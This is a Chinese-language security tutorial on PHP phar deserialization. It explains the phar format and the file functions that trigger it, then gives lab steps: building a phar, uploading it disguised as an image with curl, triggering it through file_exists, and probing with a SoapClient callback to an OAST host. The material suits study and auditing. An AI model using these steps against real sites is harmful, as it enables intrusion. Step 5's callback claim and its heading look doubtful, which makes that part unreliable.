Phar 反序列化
========================================

本节导学
----------------------------------------
学完这一节，你能判断"一个上传点加一个文件函数"能不能拼成 phar 反序列化，能自己造出带 metadata 的 phar 文件，并在目标上验证魔术方法真的被触发。
前置知识：序列化格式与魔术方法触发时机见 ``language/php/unserialize``；流封装协议见 ``language/php/stream``。
真实工作中这项技能用在两处：审计时确认"全文没有 unserialize"是否等于安全；应急时看见上传目录里后缀随意、内容含 ``__HALT_COMPILER`` 的文件，要立刻想到 metadata 被解析。

原理
----------------------------------------
phar（PHP Archive）是把 PHP 代码与资源打成一个文件的分发格式，内部由四段组成：stub、manifest、文件内容、签名。stub 是给解析器看的前缀，必须以 ``__HALT_COMPILER();`` 结尾，PHP 读到这一行就停止解析，后面的二进制数据才不会被当成 PHP 语法。

生活化的类比：phar 像一只贴着密封清单的快递箱。箱面写着"到此为止，别往下读"，箱里附一张清单，清单上有一栏"寄件人附加数据"。麻烦在于拆箱时这一栏会被按序列化格式自动还原成对象，而不是当普通文本丢掉——封条完好，但清单上的字被当成代码读了。

因果链压成一句：metadata 以序列化形式存进 manifest → 路径以 ``phar://`` 开头时 phar 扩展解析 manifest → ``phar_parse_metadata`` 调用 ``php_var_unserialize`` → 目标类被还原并触发 ``__wakeup`` 与 ``__destruct`` → 业务里只要有一次可控路径的文件操作，就等于多了一个反序列化入口。

源码位置：``ext/phar/phar.c`` 的 ``phar_parse_metadata``；文件流处理走 ``_php_stream_stat_path``（``main/streams/streams.c``），间接调用 ``phar_wrapper_stat``，所以下面那一长串文件函数都会被卷进来。

四段结构各自的作用
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
- stub：可执行前缀，形如 ``<?php __HALT_COMPILER(); ?>``，决定文件被当成 PHP 时的行为
- manifest：清单，记录归档内每个文件的权限、大小、压缩方式，以及序列化的 metadata
- 文件内容：归档里的真实数据，触发时随便放一个即可
- 签名：可选，校验归档完整性，不影响 metadata 解析

分类与判断
----------------------------------------
按触发函数分四类，共同判据是"参数能落到 ``phar://`` 上"。
- 元数据类：``fileatime``、``filectime``、``filemtime``、``stat``、``fileinode``、``fileowner``、``filegroup``、``fileperms``，判据是取一次文件属性就会解析归档。
- 读写类：``file``、``file_get_contents``、``readfile``、``fopen``、``parse_ini_file``、``unlink``、``copy``，判据是读一次或删一次即触发，``unlink`` 最容易被忽略。
- 判断存在类：``file_exists``、``is_dir``、``is_executable``、``is_file``、``is_link``、``is_readable``、``is_writeable``、``is_writable``，判据是业务把它们当"安全检查"，实际是触发器。
- 图像与哈希类：``getimagesize``、``getimagesizefromstring``、``exif_thumbnail``、``exif_imagetype``、``imageloadfont``、``imagecreatefrom***``、``hash_file``、``hash_hmac_file``、``hash_update_file``、``md5_file``、``sha1_file``、``get_meta_tags``、``get_headers``，判据是"上传后立刻做图片或哈希校验"，链路最顺。

按利用阶段分两类。
- 完整利用：目标已有可用 POP 链，phar 只负责把对象送进反序列化。
- 探测利用：目标类不可控时，用一个在 ``__wakeup`` 里写日志的类，只确认"文件函数确实吃 phar 路径"这一事实。

前置知识速查
----------------------------------------
- 生成必须关闭只读：``php -d phar.readonly=0 gen.php``，该选项是 ``PHP_INI_ALL``，写进 php.ini 才持久。
- stub 不能缺：``$p->setStub("<?php __HALT_COMPILER(); ?>");``，缺了会报 stub 不合法。
- metadata 用对象：``$p->setMetadata(new Evil());``，任意可序列化变量都可以。
- 后缀不参与识别：``.jpg``、``.gif``、无后缀都能当 phar，依据是文件头魔数。
- 路径要指向归档内真实文件：``phar:///var/www/up/x.jpg/a.txt``，``a.txt`` 必须存在才能过 stat。

环境准备
----------------------------------------
- 解释器：PHP 7.4 与 8.x 各一份，用来对照 PHP 8.0 的行为变化。
- 容器：``docker run --rm -p PORT:80 -v SOURCE_DIR:/var/www/html php:7.4-apache``。
- 靶场：vulhub 的 php 环境，或本地 LAMP，把本页 demo 放进 Web 根目录。
- 观察手段：``tail -f /var/log/apache2/error.log``，配一个会写日志的 ``__wakeup``。

第一步：造一个最小 phar
----------------------------------------
先不利用，只确认能把 metadata 写进去。
::

    <?php
    // gen.php，运行方式：php -d phar.readonly=0 gen.php
    class Marker { public $msg = 'phar-metadata'; }
    $p = new Phar('/tmp/up.jpg');
    $p->startBuffering();
    $p->addFromString('a.txt', 'x');
    $p->setStub("<?php __HALT_COMPILER(); ?>");
    $p->setMetadata(new Marker());
    $p->stopBuffering();
    echo "size=", filesize('/tmp/up.jpg'), "\n";

应看到：输出一个几百字节的文件，``xxd -l 64 /tmp/up.jpg`` 能看到 ``GBMB`` 魔数，说明归档头正常；用 ``strings`` 能搜到 ``Marker`` 与 ``phar-metadata``，说明 metadata 明文可见。

第二步：写一个会说话的触发页
----------------------------------------
把"是不是真的反序列化了"变成可观察的输出。
::

    <?php
    class Marker {
        public function __wakeup() {
            file_put_contents('/tmp/hit.txt', "wakeup " . date('c') . "\n", FILE_APPEND);
        }
    }
    // 业务里常见的一行"安全检查"
    var_dump(file_exists($_GET['f']));

请求：``http://TARGET/check.php?f=phar:///tmp/up.jpg/a.txt``

应看到：响应里是 ``bool(true)``，同时 ``/tmp/hit.txt`` 多了一行 ``wakeup``。判读要点：类定义必须在解析 phar 之前完成，缺少类定义时只会得到 ``__PHP_Incomplete_Class``，什么都不会触发。

第三步：把上传点接上去
----------------------------------------
真实场景里 phar 文件是"传上去的图片"。
::

    # 1. 把 /tmp/up.jpg 当作图片上传到 upload/avatar.jpg
    curl -F "file=@/tmp/up.jpg;filename=avatar.jpg" http://TARGET/upload.php

    # 2. 触发的路径由业务拼接，常见形态有两种
    #    直接读属性：filemtime('phar:///var/www/html/upload/avatar.jpg/a.txt')
    #    走缩略图：getimagesize('phar:///var/www/html/upload/avatar.jpg/a.txt')

应看到：``/tmp/hit.txt`` 出现新记录，且上传的图片本身在浏览器里能正常显示（前缀是合法图片时）。判读要点：图片显示正常不代表安全，触发与"能否显示"完全无关。

第四步：确认版本差异
----------------------------------------
PHP 8.0 起，phar 的 metadata 不再在解析时自动反序列化，改用 ``getMetadata()`` 显式取值。
::

    # 同一份 payload 在两个版本上的行为
    php7.4 -r 'var_dump(file_exists("phar:///tmp/up.jpg/a.txt"));'
    php8.0 -r 'var_dump(file_exists("phar:///tmp/up.jpg/a.txt"));'

应看到：7.4 下 ``__wakeup`` 被触发；8.0 下没有动静，且不报错。判读要点：这一条决定 phar 攻击在目标上是否还成立，先拿到准确版本号再决定要不要继续。

第五步：只用 unpick 类做探测
----------------------------------------
拿不到业务类时，用内置类也能观察行为，例如让 ``__wakeup`` 走网络。
::

    <?php
    // 生成指向 OAST_DOMAIN 的 metadata，观察 DNS 记录
    $p = new Phar('/tmp/probe.jpg');
    $p->startBuffering();
    $p->addFromString('a.txt', 'x');
    $p->setStub("<?php __HALT_COMPILER(); ?>");
    $p->setMetadata(new SoapClient(null, array('location' => 'http://OAST_DOMAIN/', 'uri' => 'x')));
    $p->stopBuffering();

应看到：目标访问 ``phar://`` 路径时，OAST 平台收到 DNS 或 HTTP 回连。判读要点：回连存在即证明"文件函数吃 phar 路径"成立，后续只需换成业务里真实存在的类。

验证与判读
----------------------------------------
- 成功的硬证据是副作用：日志行、外连记录、文件变化，而不是页面是否报错。
- 失败时先查三件事：类是否在解析前已定义、路径里归档内文件名是否存在、目标版本是否 8.0 以上。
- ``phar error: invalid url or non-existent path`` 通常是"归档内文件不存在"，不是 metadata 的问题。
- 想确认 metadata 到底写了什么，用 ``(new Phar($f))->getMetadata()`` 在本地读一遍。

常见坑
----------------------------------------
- 现象：生成时报 ``phar.readonly`` 相关错误。原因：未加 ``-d phar.readonly=0``，或写在了错误的 ini 里。
- 现象：本地能触发、目标不动。原因：目标版本是 8.0 及以上，metadata 不再自动反序列化。
- 现象：路径写了却报不存在。原因：``phar://`` 后面必须再接归档内的真实文件名，只写到 ``.jpg`` 结束会失败。
- 现象：上传后被重命名并重新编码。原因：上传组件对图片做了二次处理，metadata 被破坏，改传无后缀文件或换校验点。
- 现象：``file_exists`` 返回 false。原因：``phar.readonly`` 不影响读取，真正原因是权限或路径拼错。
- 现象：``__wakeup`` 里的日志没写出来。原因：类被自动加载成别处的同名类，或写目录不可写。

练习
----------------------------------------
1. 用 ``getimagesize`` 作为触发点，完整跑通一次上传到触发的链路
2. 把 metadata 换成数组，说明为什么这样不会触发反序列化
3. 在 PHP 7.4 与 8.0 上分别验证同一份 payload，记录差异并解释原因
4. 归档内文件名不存在时，观察报错信息，写出三条排错顺序
5. 组合题：目标只允许 ``.png`` 且上传后会重算尺寸，设计一条仍能保住 metadata 的路径

小结
----------------------------------------
原理：metadata 以序列化形式存在 manifest 里，任何 ``phar://`` 路径的文件操作都会解析它。
判据：有上传点、有接受路径的文件函数、目标版本低于 8.0，三条同时成立才可打。
动作：先造 phar 验证 local 触发，再接到上传链路，用日志或外连作为成功证据。

参考链接
----------------------------------------
- `PHP: Phar 与对象元数据 <https://www.php.net/manual/en/phar.using.object.php>`_
- `PHP: phar 配置项 <https://www.php.net/manual/en/phar.configuration.php>`_
- `Black Hat 2018: PHP Unserialization Vulnerability <https://i.blackhat.com/us-18/Thu-August-9/us-18-Thomas-Its-A-PHP-Unserialization-Vulnerability-Jim-But-Not-As-We-Know-It-wp.pdf>`_
- `PHP 8.0 不兼容变更 <https://www.php.net/manual/en/migration80.incompatible.php>`_